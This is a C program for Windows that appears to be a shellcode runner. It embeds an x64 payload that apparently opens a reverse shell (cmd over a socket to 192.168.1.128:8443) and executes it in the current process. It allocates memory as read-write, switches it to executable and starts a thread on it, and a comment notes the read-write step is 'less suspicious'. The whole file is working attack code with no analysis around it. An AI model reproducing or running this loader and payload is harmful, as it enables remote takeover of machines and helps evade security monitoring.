
#include <stdbool.h>
#include <windows.h>
#include <stdio.h>

int
main() {

    unsigned char payload[] = "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
                              "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
                              "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
                              "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
                              "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
                              "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
                              "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
                              "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
                              "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
                              "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
                              "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
                              "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
                              "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
                              "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
                              "\x12\xe9\x57\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33"
                              "\x32\x00\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00"
                              "\x00\x49\x89\xe5\x49\xbc\x02\x00\x20\xfb\xc0\xa8\x01\x80"
                              "\x41\x54\x49\x89\xe4\x4c\x89\xf1\x41\xba\x4c\x77\x26\x07"
                              "\xff\xd5\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x29"
                              "\x80\x6b\x00\xff\xd5\x50\x50\x4d\x31\xc9\x4d\x31\xc0\x48"
                              "\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41\xba\xea"
                              "\x0f\xdf\xe0\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58\x4c\x89"
                              "\xe2\x48\x89\xf9\x41\xba\x99\xa5\x74\x61\xff\xd5\x48\x81"
                              "\xc4\x40\x02\x00\x00\x49\xb8\x63\x6d\x64\x00\x00\x00\x00"
                              "\x00\x41\x50\x41\x50\x48\x89\xe2\x57\x57\x57\x4d\x31\xc0"
                              "\x6a\x0d\x59\x41\x50\xe2\xfc\x66\xc7\x44\x24\x54\x01\x01"
                              "\x48\x8d\x44\x24\x18\xc6\x00\x68\x48\x89\xe6\x56\x50\x41"
                              "\x50\x41\x50\x41\x50\x49\xff\xc0\x41\x50\x49\xff\xc8\x4d"
                              "\x89\xc1\x4c\x89\xc1\x41\xba\x79\xcc\x3f\x86\xff\xd5\x48"
                              "\x31\xd2\x48\xff\xca\x8b\x0e\x41\xba\x08\x87\x1d\x60\xff"
                              "\xd5\xbb\xcd\x64\x9f\x68\x41\xba\xa6\x95\xbd\x9d\xff\xd5"
                              "\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
                              "\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5";
    unsigned int payload_len = sizeof(payload);
    // Retrieve the current process ID
    DWORD pid = 0;
    pid = GetCurrentProcessId();
    if (pid == 0) {
        printf("[ERROR] Failed to obtain current process ID!\n");
        return -1;
    }

    printf("[*] Running PI with target PID: %lu\n", pid);

    // Open a handle to the current process, this must be passed to VirtualAllocEx
    HANDLE pHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (pHandle == NULL) {
        printf("Failed to acquire process handle!\n");
        return -1;
    }

    printf("[*] Successfully opened handle to PID: %lu\n", pid);

    // Allocate a block of memory that can store our shellcode, RW memory
    // protection is slightly less suspicious
    LPVOID bufferAddress = VirtualAlloc(NULL, payload_len, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE);
    if (bufferAddress == NULL) {
        printf("[ERROR] Failed to allocate memory within the process (PID: %lu)! "
               "Error: %lu\n",
               pid, GetLastError());
        return -1;
    }

    printf("[*] Memory allocated at: %p\n", bufferAddress);

    // Write the shellcode to the block of memory that we allocated with
    // VirtualAllocEx
    BOOL writeShellcode = WriteProcessMemory(pHandle, bufferAddress, payload, payload_len, NULL);
    if (writeShellcode == false) {
        printf("[ERROR] Failed to write shellcode! Using addresss: %p\n, "
               "Error: %lu\n",
               bufferAddress, GetLastError());
        VirtualFree(bufferAddress, 0, MEM_RELEASE);
        return -1;
    }

    // Update the memory protection value from RW to RWX
    DWORD lpOldProtect = NULL;
    BOOL updateMemoryProtection = VirtualProtect(bufferAddress, payload_len, PAGE_EXECUTE_READWRITE, &lpOldProtect);
    if (updateMemoryProtection == false) {
        printf("[ERROR] Failed to update memory protection (updating from RW to "
               "RWX)! Using addresss: %p\n, Error: %lu\n",
               bufferAddress, GetLastError());
        VirtualFree(bufferAddress, 0, MEM_RELEASE);
        return -1;
    }

    // Create a new thread using the shellcode buffer address as the starting
    // point
    HANDLE tHandle = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)bufferAddress, NULL, 0, NULL);
    if (tHandle == NULL) {
        printf("[ERROR] Failed to create thread within the process (PID: %lu)! "
               "Error: %lu\n",
               pid, GetLastError());
        VirtualFree(bufferAddress, 0, MEM_RELEASE);
        return -1;
    }

    // Wait for the thread to return - not required, but it definitely makes the
    // demonstration much cleaner
    printf("[*] Waiting for the thread to return...\n");
    WaitForSingleObject(tHandle, INFINITE);

    // Update the memory protection value from RWX to RW
    updateMemoryProtection = VirtualProtect(bufferAddress, payload_len, PAGE_READWRITE, &lpOldProtect);
    if (updateMemoryProtection == false) {
        printf("[ERROR] Failed to update memory protection (toggling back to RW)! "
               "Using addresss: %p/n, Error: %lu\n",
               bufferAddress, GetLastError());
        VirtualFree(bufferAddress, 0, MEM_RELEASE);
        return -1;
    }

    // Clean up open handles and free the shellcode buffer memory
    CloseHandle(pHandle);
    CloseHandle(tHandle);
    VirtualFree(bufferAddress, 0, MEM_RELEASE);

    printf("[*] Process injection complete.\n");

    return 0;
}